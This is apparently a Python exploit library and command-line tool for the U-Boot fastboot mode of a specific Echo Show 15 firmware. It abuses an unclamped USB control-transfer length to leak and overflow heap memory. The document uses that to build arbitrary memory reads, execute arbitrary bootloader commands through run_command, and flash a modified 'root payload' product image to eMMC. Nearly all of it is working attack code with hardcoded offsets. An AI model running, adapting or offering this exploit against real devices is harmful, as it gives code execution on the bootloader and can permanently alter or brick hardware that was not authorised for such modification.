#!/usr/bin/env python3
"""Cypress U-Boot fastboot exploit library / CLI.

Target: Echo Show 15 (2nd gen, "cypress"), Fire OS PS75751.7860N (build
0037146768516), U-Boot version 01.01.250805.194532.  Tested with the Echo in
U-Boot fastboot mode (USB 18d1:4ee7); it reported "unlocked: yes" in getvar.

The bug (U-Boot 2019.04, drivers/usb/gadget/f_fastboot.c fastboot_setup()) is
that CLEAR_FEATURE(ENDPOINT_HALT) returns ctrl->wLength as the transfer length
without clamping it to USB_BUFSIZ (4096).  composite_setup() then queues the
shared 4096-byte ep0 request buffer for up to 65535 bytes in either direction:

  0xC2 (IN)  -> up to 64 KiB heap over-read  (leak)
  0x42 (OUT) -> up to 64 KiB heap overflow  (write into the leak buffer)

The leaked 64 KiB contains the active usb_configuration at offset 0x1040:
  +0x10 (leak offset 0x1050): c->descriptors        (NULL normally)
  +0x68 (leak offset 0x10a8): c->interface[0]       (pointer to f_fastboot)
Writing those two fields with 0x42 gives:
  * arbitrary read: point c->descriptors at a fake descriptor array
    [target, NULL] at SCRATCH, then GET_DESCRIPTOR(CONFIGURATION) copies
    bLength bytes from target through the descriptor walker;
  * code execution: point c->interface[0] at a fake struct usb_function at
    SCRATCH whose setup pointer (+0x50) is U-Boot's run_command, then a
    vendor request for interface 0 (0xC1) calls run_command(fake, ctrl).
run_command() then runs e.g. `store write ... product ...` or `store read`.

Offsets below are for this U-Boot / firmware only.  Do not use on another
build without re-deriving them.

The two small raw-USB helpers (tools/uurb, tools/uctlreq) are built with
`make -C tools`.  Requires pyusb (`python3-usb` / `pip install pyusb`) for
the fastboot bulk endpoints and libusb permissions (see udev/).
"""
import argparse
import os
import struct
import subprocess
import sys
import tempfile
import time

VID = 0x18d1
PID = 0x4ee7

SCRATCH = 0x10200000          # fastboot download buffer in U-Boot RAM
STAGED = 0x18000000           # second-stage fake function/command
RUN_COMMAND = 0xDFE5A7BC      # U-Boot run_command(const char *, int)
OFF_DESCRIPTORS = 0x1050      # usb_configuration->descriptors in the leak
OFF_INTERFACE0 = 0x10a8       # usb_configuration->interface[0] in the leak
LEAK_PREFIX = 0x10B0          # enough to cover both fields
LEAK_LEN = 65535
PRODUCT_SIZE = 0xC00000       # 12 MiB raw product partition on cypress
EP0_BUFSIZ = 4096

HERE = os.path.dirname(os.path.abspath(__file__))


class FastbootError(RuntimeError):
    pass


def _helper(name, helper_dir=None):
    d = helper_dir or HERE
    p = os.path.join(d, name)
    if not os.access(p, os.X_OK):
        raise FastbootError(
            f"missing helper {p}; run: make -C {os.path.dirname(HERE) or '.'}/tools"
        )
    return p


class CypressFastboot:
    def __init__(self, helper_dir=None, device=None):
        try:
            import usb.core
            import usb.util
        except ImportError as e:
            raise FastbootError("pyusb is required (python3-usb or pip install pyusb)") from e
        self._usb = usb
        self.dev = device or usb.core.find(idVendor=VID, idProduct=PID)
        if self.dev is None:
            raise FastbootError(
                "no fastboot device 18d1:4ee7 found (is the Echo in U-Boot fastboot?)"
            )
        try:
            self.dev.set_configuration()
        except Exception:
            pass
        try:
            usb.util.claim_interface(self.dev, 0)
        except Exception:
            pass
        self.ep_out = 0x01
        self.ep_in = 0x81
        self.dp = f"/dev/bus/usb/{int(self.dev.bus):03d}/{int(self.dev.address):03d}"
        self.helper_dir = helper_dir or HERE
        self.uurb = _helper("uurb", self.helper_dir)
        self.uctlreq = _helper("uctlreq", self.helper_dir)
        self._tmp = tempfile.mkdtemp(prefix="cypress-fb-")
        self._n = 0
        # Fresh leak; remember the original pointers for restore().
        first = self.leak(LEAK_PREFIX)
        self.label = struct.unpack_from("<Q", first, 0x1040)[0]
        self.orig_iface = struct.unpack_from("<Q", first, OFF_INTERFACE0)[0]
        self.orig_desc = struct.unpack_from("<Q", first, OFF_DESCRIPTORS)[0]
        if self.label != 0xDFF32A59:
            raise FastbootError(
                "unexpected U-Boot heap layout (not PS75751.7860N or already modified; "
                f"power-cycle the Echo): label={self.label:#x}"
            )
        if self.orig_iface == 0 or self.orig_iface == SCRATCH or self.orig_desc != 0:
            raise FastbootError(
                "gadget looks already modified (power-cycle the Echo to reset it): "
                f"interface[0]={self.orig_iface:#x} descriptors={self.orig_desc:#x}"
            )

    def _tmpfile(self, name):
        self._n += 1
        return os.path.join(self._tmp, f"{self._n}-{name}")

    def _run(self, args, timeout=15):
        r = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
        if r.returncode != 0:
            raise FastbootError(
                f"{os.path.basename(args[0])} failed rc={r.returncode}: "
                f"{(r.stdout + r.stderr).strip()}"
            )
        return r

    def leak(self, length=LEAK_LEN):
        """Read `length` bytes from the ep0 buffer and past it (IN 0xC2)."""
        out = self._tmpfile("leak.bin")
        self._run([self.uurb, self.dp, str(length), "0xC2", "-", out])
        data = open(out, "rb").read()
        if len(data) != length:
            raise FastbootError(f"leak returned {len(data)} bytes, expected {length}")
        return data

    def write_prefix(self, data):
        """Overwrite the ep0 buffer and adjacent heap with data (OUT 0x42)."""
        path = self._tmpfile("prefix.bin")
        with open(path, "wb") as f:
            f.write(data)
        self._run([self.uurb, self.dp, str(len(data)), "0x42", path])

    def set_gadget(self, descriptors=None, interface=None):
        """Patch descriptors (leak+0x1050) and/or interface[0] (leak+0x10a8)."""
        p = bytearray(self.leak(LEAK_PREFIX))
        if descriptors is not None:
            struct.pack_into("<Q", p, OFF_DESCRIPTORS, descriptors)
        if interface is not None:
            struct.pack_into("<Q", p, OFF_INTERFACE0, interface)
        self.write_prefix(bytes(p))

    def restore(self):
        self.set_gadget(descriptors=self.orig_desc, interface=self.orig_iface)

    # ---- raw fastboot bulk download (pyusb) ----
    def _fb_write(self, data, timeout=3000):
        self.dev.write(self.ep_out, data, timeout=timeout)

    def _fb_read_once(self, timeout=300, size=512):
        try:
            return bytes(self.dev.read(self.ep_in, size, timeout=timeout))
        except self._usb.core.USBTimeoutError:
            return None

    def download(self, data, timeout=30):
        """Send `data` to U-Boot's fastboot download buffer at SCRATCH."""
        total = len(data)
        if total == 0:
            raise FastbootError("empty download")
        self._fb_write(f"download:{total:08x}".encode(), timeout=2000)
        resp = None
        t0 = time.time()
        while time.time() - t0 < 5:
            resp = self._fb_read_once(timeout=1000)
            if resp is not None:
                break
        if not resp or not resp.startswith(b"DATA"):
            raise FastbootError(f"fastboot download: no DATA response ({resp!r})")

        off = 0
        chunk = 4088
        while off < total:
            remain = total - off
            take = min(chunk, remain)
            if take % 512 == 0:
                if take > 8:
                    take -= 8
                elif remain > take:
                    take = min(remain, 4088)
            part = data[off:off + take]
            self._fb_write(part, timeout=3000)
            off += take
        final = None
        t0 = time.time()
        while time.time() - t0 < timeout:
            resp = self._fb_read_once(timeout=2000)
            if resp is not None:
                final = resp
                if b"OKAY" in resp or b"FAIL" in resp:
                    break
        if not final or b"OKAY" not in final:
            raise FastbootError(f"fastboot download failed: {final!r}")

    # ---- exploit primitives ----
    def trigger(self, request_type=0xC1, request=1, value=0, index=0, length=0):
        """Send the vendor interface request that calls interface[0]->setup."""
        self._run([self.uctlreq, self.dp, str(length), hex(request_type),
                   str(request), str(value), str(index)], timeout=35)

    def run_cmd(self, cmd):
        """Run one U-Boot command as root of the boot loader."""
        if isinstance(cmd, str):
            cmd = cmd.encode()
        if not cmd or len(cmd) >= 0x50:
            raise FastbootError("command must be 1..79 bytes")
        fake = bytearray(0x58)
        fake[:len(cmd)] = cmd
        struct.pack_into("<Q", fake, 0x50, RUN_COMMAND)
        try:
            self.download(bytes(fake))
            self.set_gadget(descriptors=self.orig_desc, interface=SCRATCH)
            self.trigger()
        finally:
            try:
                self.restore()
            except Exception:
                pass

    def read_config(self, wlen=4096):
        """GET_DESCRIPTOR(CONFIGURATION) with current descriptors pointer."""
        out = self._tmpfile("desc.bin")
        self._run([self.uctlreq, self.dp, str(wlen), "0x80", "6", "0x0200", "0", out])
        return open(out, "rb").read()

    def arb_read(self, target, wlen=4096):
        """Read up to target[0] bytes from arbitrary RAM (descriptor walker).

        The first byte at target is the descriptor bLength; 0 returns b''.
        """
        try:
            self.download(struct.pack("<QQ", target, 0))
            self.set_gadget(descriptors=SCRATCH, interface=self.orig_iface)
            resp = self.read_config(wlen)
        finally:
            try:
                self.restore()
            except Exception:
                pass
        if len(resp) < 9 + 23:
            return b""
        n = len(resp) - 9 - 23
        return resp[9:9 + n]

    def flash_product(self, image_path, verify=True, require_marker=True):
        """Stage store write, download a product image and write it to eMMC."""
        image = open(image_path, "rb").read()
        if len(image) != PRODUCT_SIZE:
            raise FastbootError(
                f"{image_path}: size {len(image)} is not cypress product size {PRODUCT_SIZE}"
            )
        marker = b"# Echo Show 15 (2nd gen, cypress) root payload"
        moff = image.find(marker)
        if moff < 0 and require_marker:
            raise FastbootError(f"{image_path}: root payload marker not found; refusing to flash")

        # Stage a fake usb_function whose command writes memory to product.
        blob = bytearray(0xB8)
        cmd1 = b"cp.l 0x10200060 0x18000000 0x20"   # 0x20 longwords = 0x80 bytes
        blob[:len(cmd1)] = cmd1
        struct.pack_into("<Q", blob, 0x50, RUN_COMMAND)
        cmd2 = f"store write 0x10200000 product 0 {len(image):#x}".encode()
        blob[0x60:0x60 + len(cmd2)] = cmd2
        struct.pack_into("<Q", blob, 0xB0, RUN_COMMAND)

        try:
            self.download(bytes(blob))
            self.set_gadget(descriptors=self.orig_desc, interface=SCRATCH)
            self.trigger()                          # runs cmd1: copies cmd2+setup
            staged = self.arb_read(STAGED)
            if not staged.startswith(cmd2):
                raise FastbootError(f"staging failed: {staged[:64]!r}")
            self.restore()
            self.download(image)
            self.set_gadget(descriptors=self.orig_desc, interface=STAGED)
            self.trigger()                          # runs cmd2: store write ...
        finally:
            try:
                self.restore()
            except Exception:
                pass

        if verify and moff >= 0:
            self.run_cmd(f"store read 0x10500000 product {moff:#x} 0x200; echo")
            got = self.arb_read(0x10500000)
            # arb_read returns bLength bytes, where bLength is the first byte
            # at the target ('#' = 0x23 = 35 bytes of zlock.rc here).
            if not got or got != image[moff:moff + len(got)]:
                raise FastbootError(
                    f"readback at {moff:#x} does not match payload: {got[:40]!r}"
                )
        return moff

    def close(self):
        try:
            self._usb.util.release_interface(self.dev, 0)
        except Exception:
            pass
        try:
            import shutil
            shutil.rmtree(self._tmp, ignore_errors=True)
        except Exception:
            pass

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("leak", help="show fields from the 64 KiB leak")
    p = sub.add_parser("cmd", help="run a U-Boot command via run_command")
    p.add_argument("command", nargs=argparse.REMAINDER)
    p = sub.add_parser("peek", help="arb_read target[0] bytes at an address")
    p.add_argument("address", type=lambda x: int(x, 0))
    p = sub.add_parser("flash", help="flash a modified product image")
    p.add_argument("image")
    p.add_argument("--no-verify", action="store_true")
    p.add_argument("--allow-unmarked", action="store_true",
                   help="allow an image without the root payload marker (stock restore)")
    args = ap.parse_args()

    try:
        with CypressFastboot() as fb:
            print(f"device {fb.dp}", file=sys.stderr)
            if args.cmd == "leak":
                d = fb.leak(LEAK_LEN)
                print(f"leak bytes: {len(d)} (nonzero up to {max(i for i, b in enumerate(d) if b):#x})")
                print(f"interface[0] @0x10a8 = {fb.orig_iface:#x}")
                print(f"descriptors  @0x1050 = {fb.orig_desc:#x}")
                import struct as _s
                for off in (0x1040, 0x1050, 0x1058, 0x1070, 0x10a0, 0x10a8):
                    print(f"  {off:#06x}: {_s.unpack_from('<Q', d, off)[0]:#018x}")
            elif args.cmd == "cmd":
                cmd = " ".join(args.command)
                if not cmd:
                    raise FastbootError("empty command")
                print(f"run: {cmd}")
                fb.run_cmd(cmd)
            elif args.cmd == "peek":
                d = fb.arb_read(args.address)
                print(d.hex(" ") if not d else d.hex(" "))
                if d:
                    try:
                        print(d.decode())
                    except UnicodeDecodeError:
                        pass
            elif args.cmd == "flash":
                off = fb.flash_product(args.image, verify=not args.no_verify,
                                       require_marker=not args.allow_unmarked)
                if off >= 0:
                    print(f"flashed {args.image} to product; payload readback ok at {off:#x}")
                else:
                    print(f"flashed {args.image} to product (no payload marker; readback skipped)")
    except (FastbootError, subprocess.TimeoutExpired) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
